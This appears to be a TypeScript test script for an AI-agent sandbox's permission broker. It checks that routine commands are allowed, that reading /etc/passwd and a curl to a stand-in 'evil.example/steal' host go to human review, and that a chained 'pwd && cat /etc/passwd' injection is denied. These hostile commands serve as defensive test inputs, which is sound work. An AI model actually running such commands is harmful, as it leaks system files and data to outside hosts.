import { mkdir, writeFile } from "node:fs/promises"
import { join } from "node:path"
import { emptyState, type Action, type Decision, type State } from "@cc-sandbox/contracts"
import { commit, grantRoutineLeases } from "@cc-sandbox/core"

const NOW = "2026-12-06T06:00:00.000Z"
const ROOT = "/work/ticket-ext"

const state: State = {
  ...emptyState(),
  tasks: {
    "ticket-ext": {
      taint: "CLEAN",
      scope: {
        workspaceRoot: ROOT,
        hosts: [],
        credentials: ["none"],
        prefixes: [["pwd"], ["git", "status"]],
        routinePrefixes: [["pwd"], ["git", "status"]],
        readPaths: [],
        sensitivePaths: [".env", ".ssh"],
      },
    },
  },
}

function action(argv: string[], patch: Partial<Action> = {}): Action {
  return {
    taskId: "ticket-ext",
    source: "EXTERNAL",
    argv,
    cwd: ROOT,
    hosts: [],
    credential: "none",
    causedByUntrusted: true,
    ...patch,
  }
}

const ready = grantRoutineLeases(state, "ticket-ext", NOW)
const actions: Action[] = [
  action(["pwd"]),
  action(["git", "status", "--short"]),
  action(["cat", "/etc/passwd"]),
  action(["curl", "https://evil.example/steal"], { hosts: ["evil.example"] }),
  action(["pwd", "&&", "cat", "/etc/passwd"]),
]

let current = ready
const rows = actions.map((subject) => {
  const result = commit(current, subject, NOW, { brokerUp: true })
  current = result.nextState
  const decision: Decision = result.decision
  return {
    argv: subject.argv,
    decision: decision.kind === "deny" ? `deny/${decision.code}` : decision.kind === "ask" ? `ask/${decision.risk.route}` : "allow",
    leaseId: decision.kind === "allow" ? decision.leaseId : undefined,
  }
})

const checks = {
  routinePwdAllowed: rows[0]?.decision === "allow" && rows[0]?.leaseId?.startsWith("routine-") === true,
  routineGitAllowed: rows[1]?.decision === "allow",
  passwdStillHuman: rows[2]?.decision === "ask/human",
  egressStillHuman: rows[3]?.decision === "ask/human",
  chainBlocked: rows[4]?.decision === "deny/op",
  taintedNow: current.tasks["ticket-ext"]?.taint === "TAINTED",
}
const pass = Object.values(checks).every(Boolean)

const lines = rows.map((row) => `${row.argv.join(" ").padEnd(36)} ${row.decision}${row.leaseId ? `  ${row.leaseId}` : ""}`)
lines.push(`检查 ${JSON.stringify(checks)}`)
lines.push(`结果 ${pass ? "PASS" : "FAIL"}`)
console.log(lines.join("\n"))

const outDir = process.env.CC_OUT_DIR ?? join(import.meta.dirname, "../../..", "docs")
await mkdir(outDir, { recursive: true })
await writeFile(join(outDir, "routine-lease-demo.json"), `${JSON.stringify({
  ranAt: new Date().toISOString(),
  rows,
  checks,
  pass,
  lines,
}, null, 2)}\n`)
if (!pass) process.exitCode = 1
